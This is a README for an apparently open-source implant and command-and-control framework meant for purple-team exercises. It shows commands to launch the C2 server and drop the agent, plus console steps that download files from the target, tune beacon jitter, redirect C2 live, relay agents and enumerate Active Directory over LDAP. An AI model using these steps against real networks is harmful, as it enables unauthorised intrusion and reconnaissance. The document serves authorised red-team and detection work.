# MBC — a bytecode implant you actually want to operate

MBC is a tiny bytecode VM for adversary-emulation and purple-team work.
Drop one binary on a box, and from that point on you barely touch the
machine again: everything the operator does afterwards — recon, module
runs, tooling, cleanup — is bytecode, sent over the wire and executed by
the VM.

We built it around four ideas that make exercises pleasant instead of
painful:

**Removable logic, disposable code.**
The implant is a ~70 KB interpreter with no compiled-in capability of its
own. Capabilities are small bytecode modules you send at runtime
(`runbc wrappers/native_os_pid.bc`). Both red and blue teams can study,
capture and replay exactly the bytes that ran — perfect for tea-room
arguments about detection gaps.

**One binary, every host.**
One C codebase, no mandatory dependencies, builds to Linux, macOS and
Windows — including a warning-clean MinGW cross-build straight from
Linux, smoke-tested under Wine. Same agent behavior on both platforms.

**It should not die on you.**
A faulting native call (bad signature, bad pointer — dynamic FFI is
exactly where that happens) is caught by the guarded-call layer: the VM
reports `ffi error 6` and keeps running, on Windows and POSIX alike. A
module that raises, halts, or blows up unloads and the loop carries on.
Mistakes cost you a job, not the implant.

**You can reason about it, and so can the defenders.**
Deny-by-default policy (network, filesystem, process, FFI), a typed config
store the alter both sides can flip at runtime, per-module namespace
isolation, and full English documentation. Training value comes from
things being explainable, not from obscurity.

## The loop, in practice

```sh
# one terminal: your console
python3 server/taramis_server.py --port 9001

# the target: one binary, one line
./mbc -n agents/taramis_agent.bc
```

```
taramis> use 1
taramis(1·linux)> runbc sysinfo
taramis(1·linux)> runbc proc_list
taramis(1·linux)> download /etc/hostname hostname.txt
taramis(1·linux)> c2 jitter 400          # beacon now sleeps 0–800ms extra
```

For directory recon the console carries AD-shaped builtins that still
fork nothing — no `net.exe`, no `nltest`, no `ldapsearch`, no PowerShell:

```
taramis(1·linux)> dns _ldap._tcp.dc._msdcs.corp.local srv   # find the DCs
taramis(2·win)>   ad dc                                      # DC + forest + sites
taramis(2·win)>   ad sessions                                # who is connected now
taramis(2·win)>   ad users dc01.corp.local                   # domain accounts
taramis(2·win)>   ldap ou=people,dc=corp,dc=local "(objectClass=person)" \
                         bind=corp\jdupont pass=...
```

That's the whole experience: TAB-complete a module name, stream its
output, `last` to re-run it, an empty line repeats it. Jobs print their
failure reason when they die — debugging a module happens from the same
console, no shell on the target needed.

## Modules: written like normal code

Jobs are written in MBC1 — a deliberate Python subset (`.tlg`/`.mbc1`)
that compiles to bytecode. If you can read Python, you can read an
implant module:

```python
lib("kernel32.dll")
extern("BOOL WINAPI GetComputerNameW(LPWSTR lpBuffer, LPDWORD nSize)")

def main():
    config.set("POLY", "FFI", 1)
    print("hostname:", GetComputerNameW())   # the extern auto-wraps OUT WSTR
```

The interesting part is the FFI layer: resolve a symbol by name, call it,
pass `mem.ptr(...)` buffers for structs — the same workflow you'd use in C,
here scripted. Each native call runs under the fault guard; get the
signature wrong and you get an error value, not a dead implant.

`wrappers/` ships a growing pack of ready-made modules for both platforms —
process and user enumeration, environment discovery, network state, file
transfer jobs — compile-checked on Linux and Windows, runnable from the
console by bare name.

## Beacons: the way agents talk

The standard transport is plain TCP, but agents can beacon over HTTP too,
speak both, and are configured live:

- transport, C2 host/port and sleep/jitter are **runtime config**: change
  them on a live agent with `c2 ...` and the next beacon adapts — redirect
  a beacon mid-exercise without re-dropping anything;
- jitter (`c2 jitter <ms>`) randomizes the cycle 0..N ms around the base;

And agents can relay each other: an agent in link mode accepts TCP from
downstream agents and multiplexes them up the chain — one direct box
exposes the whole segment to your console.

## Under the hood

| piece | what it is |
|---|---|
| `src/` | C11 VM (stack, procs, typed config), hostcalls, platform layer |
| `tools/` | `taramis_lang` compiler, `bcasm` assembler, debugger, test harnesses |
| `wrappers/` | the purple-team module pack |
| `agents/` | the bytecode agent + server-side builtins |
| `server/` | the operator console (TCP + HTTP beacon listeners) |
| `docs/` | full documentation, in English |

Tests matter here — the repo runs a full regression on every change: VM
unit tests, bytecode suites, native-FFI suites (including deliberate
faults), wrapper smoke, a real server+agent end-to-end (TCP and HTTP,
including an agent that re-points its C2 live), and the cross-build.

```sh
bash tools/test_nonregression.sh
python3 tools/test_taramis_e2e.py
```

Defenders: yes, read the source. Detection engineering against tooling
you fully understand is the entire point of purple work.

## A note on scope

MBC ships no exploits, no evasion tricks, no credential theft. It is a
programmable runtime for authorized exercises — the payload of the
payload is yours, and the operator shoulders the authorization checks.
Use it on networks you are paid to be on.
